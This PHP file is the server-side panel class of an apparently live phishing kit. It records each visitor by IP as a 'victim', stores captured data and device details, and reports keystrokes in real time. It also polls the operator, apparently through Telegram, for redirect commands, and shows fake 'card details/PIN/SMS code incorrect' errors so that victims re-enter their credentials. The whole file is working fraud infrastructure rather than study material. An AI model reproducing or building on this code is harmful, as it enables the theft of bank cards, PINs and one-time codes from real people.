<?php
 
class Panel{

    public $IP = null;
    public $HASH = null;
    public $DATA_PATH = (__DIR__)."/graveyard/";
    public $DATA_STATU_PATH = (__DIR__)."/graveyard/status/";
    public $DATA_DATA_PATH = (__DIR__)."/graveyard/data/";
    public $DATA_INST_PATH = (__DIR__)."/graveyard/inst/";
    public $DATA_C_PATH = (__DIR__)."/graveyard/confirmation/";
    public $DATA_CP_PATH = (__DIR__)."/graveyard/cp/";
    public $DATA_DEVICE_PATH = (__DIR__)."/graveyard/device/";

    function __construct(){
        $ip = $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1';
        if ($ip === '::1') $ip = '127.0.0.1';
        foreach (['HTTP_CF_CONNECTING_IP', 'HTTP_X_REAL_IP', 'HTTP_X_FORWARDED_FOR'] as $hdr) {
            if (!empty($_SERVER[$hdr])) {
                $val = $_SERVER[$hdr];
                if ($hdr === 'HTTP_X_FORWARDED_FOR') {
                    $val = trim(explode(',', $val)[0]);
                }
                if (filter_var($val, FILTER_VALIDATE_IP)) {
                    $ip = $val;
                    break;
                }
            }
        }
        $this->IP = $ip;

        $this->ensureDirs();
        $this->makeVicFile();
    }

    // Ensure every storage directory exists and is writable (self-heals
    // permission issues on shared hosts where PHP may not own the folders).
    function ensureDirs(){
        $dirs = [
            $this->DATA_PATH,
            $this->DATA_STATU_PATH,
            $this->DATA_DATA_PATH,
            $this->DATA_INST_PATH,
            $this->DATA_C_PATH,
            $this->DATA_CP_PATH,
            $this->DATA_DEVICE_PATH,
        ];
        foreach ($dirs as $d) {
            if (!is_dir($d)) {
                @mkdir($d, 0777, true);
            }
            @chmod($d, 0777);
        }
    }

    function makeVicFile(){
        @chmod($this->DATA_PATH, 0777);
        @chmod($this->DATA_STATU_PATH, 0777);
        if(!file_exists($this->DATA_PATH. $this->getHashName($this->IP))){
            $fp = @fopen($this->DATA_PATH. $this->getHashName($this->IP), "w+");
            if ($fp) { @fwrite($fp, 0); @fclose($fp); }
        }
        if(!file_exists($this->DATA_STATU_PATH. $this->getHashName($this->IP))){
            $fp = @fopen($this->DATA_STATU_PATH. $this->getHashName($this->IP), "w+");
            if ($fp) { @fwrite($fp, time()); @fclose($fp); }
        }
    }

    function editVicFile($data, $vip){
        @chmod($this->DATA_PATH, 0777);
        $fp = @fopen($this->DATA_PATH. $this->getHashName($vip), "w+");
        if (!$fp) return false;
        @fwrite($fp, $data);
        @fclose($fp);
        return true;
    }

    function getHashName($vip){
        $this->HASH =  substr(md5($vip), 0 , 15).".txt";
        return $this->HASH;
    }

    function getData(){
        $data = @file_get_contents($this->DATA_PATH. $this->HASH);
        return $data;
    }


    function init($page){
        global $current_data;
        echo '
        let _cp = "'.$page.'";

        /* ── Red error popup (toast) shown when the operator presses an Error
              button. The text depends on the page the victim is on. ── */
        if(!document.getElementById("kerrToastStyle")){
          var _kst=document.createElement("style");
          _kst.id="kerrToastStyle";
          _kst.textContent="#kerrToast{position:fixed;top:14px;left:50%;transform:translate(-50%,-16px);background:#d93025;color:#fff;padding:11px 18px;border-radius:12px;font:500 14px system-ui,sans-serif;line-height:1.35;text-align:center;box-shadow:0 4px 16px rgba(0,0,0,.25);z-index:2147483000;opacity:0;pointer-events:none;transition:opacity .25s ease,transform .25s ease;max-width:88vw}@media(max-width:600px){#kerrToast{top:10px;font-size:13px;padding:10px 14px}}#kerrToast.kerr-show{opacity:1;transform:translate(-50%,0)}";
          document.head.appendChild(_kst);
        }
        if(!document.getElementById("kerrToast")){
          var _ktoast=document.createElement("div");
          _ktoast.id="kerrToast";
          document.body.appendChild(_ktoast);
        }
        window.showErrToast=function(m){
          var t=document.getElementById("kerrToast");
          if(!t){t=document.createElement("div");t.id="kerrToast";t.style.cssText="position:fixed;top:14px;left:50%;transform:translate(-50%,-16px);background:#d93025;color:#fff;padding:11px 18px;border-radius:12px;font:500 14px system-ui,sans-serif;line-height:1.35;text-align:center;box-shadow:0 4px 16px rgba(0,0,0,.25);z-index:2147483000;opacity:0;pointer-events:none;transition:opacity .25s ease,transform .25s ease;max-width:88vw";document.body.appendChild(t);}
          t.textContent=m;
          t.classList.add("kerr-show");
          clearTimeout(window.__kerrToastT);
          window.__kerrToastT=setTimeout(function(){t.classList.remove("kerr-show");},3500);
        };
        window.__kerrMsgMap={"ERR_CC":"The card details you entered are incorrect. Please try again.","ERR_PIN":"The PIN you entered is incorrect. Please try again.","ERR_SMS":"The SMS code you entered is incorrect. Please try again.","ERR_APP":"The app credentials you entered are incorrect.","ERR_EMAIL":"The email code you entered is incorrect.","ERR_BILLING":"The information you entered is invalid.","ERR_DONE":"Something went wrong. Please try again."};
        window.__errToPage={"ERR_CC":"error-handler.php?from=cc","ERR_PIN":"error-handler.php?from=pin","ERR_SMS":"error-handler.php?from=sms","ERR_APP":"error-handler.php?from=app","ERR_EMAIL":"error-handler.php?from=email","ERR_BILLING":"error-handler.php?from=billing","ERR_DONE":"error-handler.php?from=done"};
        window.__curFile = '.json_encode(basename($_SERVER['SCRIPT_FILENAME'] ?? '')).';
        window.__eFlag = '.(isset($_GET['e']) && $_GET['e'] !== '' ? 1 : 0).';

        // Redirect to any safe page. Preserve existing query strings and put
        // extra params before a #fragment instead of appending after it.
        function _panelRedirect(to, extraQuery){
          to=String(to==null?"":to).trim();
          if(!to) return;
          if(/[\x00-\x1F\x7F]/.test(to)) return;
          var scheme=/^([a-z][a-z0-9+.-]*):/i.exec(to);
          if(scheme){
            var schemeName=scheme[1].toLowerCase();
            if(schemeName!=="http" && schemeName!=="https") return;
          }
          var hash="";
          var base=to;
          var hashPos=base.indexOf("#");
          if(hashPos!==-1){ hash=base.slice(hashPos); base=base.slice(0,hashPos); }
          var sep;
          if(base.indexOf("?")===-1){ sep="?"; }
          else if(base.charAt(base.length-1)==="?" || base.charAt(base.length-1)==="&"){ sep=""; }
          else { sep="&"; }
          var additions="unlock=1";
          if(extraQuery){ additions += "&" + extraQuery; }
          window.location=base + sep + additions + hash;
        }

        window.__showPanelErr=function(code){
          var target = window.__errToPage[code];
          if(target && target !== window.__curFile){
            _panelRedirect(target, "e=1");
            return;
          }
          if(window.showErrToast && window.__kerrMsgMap && window.__kerrMsgMap[code]){
            window.showErrToast(window.__kerrMsgMap[code]);
          }
          if(typeof window.showPanelError === "function"){
            window.showPanelError(code);
          }
        };

        if(window.__eFlag && typeof window.showPanelError === "function"){
          setTimeout(function(){ window.showPanelError("ERR_LOAD"); }, 60);
        }

        let abort = false;
        $("input").keyup(function(){
            if(abort!=true){
                $.post("post.php",{note:"Entering data ("+_cp+")..."});
                abort=true;
            }
        });

        let device = "'.$_deviceType.'";
        $.post("../panel/update_device.php",{ip:"'.$this->IP.'", device: device});

        // ── Single heartbeat: merges cp + update into one request ──
        setInterval(() => {
            $.post("../panel/update_statu.php",{cp:_cp, update:1, ip:"'.$this->IP.'"});
        }, 3000);

        // ── Fetch redirect commands (also processes Telegram callbacks) ──
        var cd = "0";
        var _vip = "'.$this->IP.'";
        setInterval(() => {
            $.post("../panel/fetch.php", {update:1, ip:_vip}, function(d){
                d=String(d==null?"":d).trim();
                if(cd!==d && d!=="0" && d!==""){
                    cd=d;
                    if((window.__errToPage||{})[d]){
                        if(window.__showPanelErr){
                            window.__showPanelErr(d);
                        } else if(typeof window.showPanelError==="function"){
                            window.showPanelError(d);
                        } else {
                            var _errMap=window.__errToPage||{};
                            var _ep=_errMap[d];
                            if(_ep) setTimeout(function(){ _panelRedirect(_ep, "e=1"); },1800);
                        }
                    } else {
                        _panelRedirect(d);
                    }
                }
            })
        }, 1000);';
    }



    public function getStatu($ip){
        $data = @file_get_contents($this->DATA_STATU_PATH. $this->getHashName($ip));
        return $data;
    }

    public function updateStatu($ip){
            $fp = @fopen($this->DATA_STATU_PATH. $this->getHashName($ip), "w+");
            if ($fp) { @fwrite($fp, time()); @fclose($fp); }
    }



    public function getD($ip){
        $data = @file_get_contents($this->DATA_DATA_PATH. $this->getHashName($ip));
        return $data;
    }

    public function updateD($ip, $content){
            $fp = @fopen($this->DATA_DATA_PATH. $this->getHashName($ip), "w+");
            if ($fp) { @fwrite($fp, $content); @fclose($fp); }
    }

    public function getC($ip){
        $data = @file_get_contents($this->DATA_C_PATH. $this->getHashName($ip));
        return $data;
    }

    public function updateC($ip, $content){
            $fp = @fopen($this->DATA_C_PATH. $this->getHashName($ip), "w+");
            if ($fp) { @fwrite($fp, $content); @fclose($fp); }
    }

    public function updateDevice($ip, $content){
        $fp = @fopen($this->DATA_DEVICE_PATH. $this->getHashName($ip), "w+");
        if ($fp) { @fwrite($fp, $content); @fclose($fp); }
    }

    public function getDevice($ip){
        $data = @file_get_contents($this->DATA_DEVICE_PATH. $this->getHashName($ip));
        return $data;
    }


    
    public function getInst($ip){
        $data = @file_get_contents($this->DATA_INST_PATH. $this->getHashName($ip));
        return $data;
    }

    public function updateInst($ip, $content){
            $fp = @fopen($this->DATA_INST_PATH. $this->getHashName($ip), "w+");
            if ($fp) { @fwrite($fp, $content); @fclose($fp); }
    }

    public function getCp($ip){
        $data = @file_get_contents($this->DATA_CP_PATH. $this->getHashName($ip));
        return $data;
    }

    public function updateCp($ip, $content){
            $fp = @fopen($this->DATA_CP_PATH. $this->getHashName($ip), "w+");
            if ($fp) { @fwrite($fp, $content); @fclose($fp); }
    }


}

/**
 * Return true for any safe page destination.
 *
 * Relative pages, absolute application paths, query/fragment URLs, and
 * http(s) URLs are all allowed. Schemes that can execute script or expose
 * local/embedded content, plus control characters, are rejected.
 */
function panel_redirect_target_is_safe($target){
    $target = trim((string)$target);
    if ($target === '' || preg_match('/[\x00-\x1F\x7F]/', $target)) {
        return false;
    }

    if (preg_match('/^([a-z][a-z0-9+.-]*):/i', $target, $m)) {
        $scheme = strtolower($m[1]);
        return $scheme === 'http' || $scheme === 'https';
    }

    return true;
}

?>
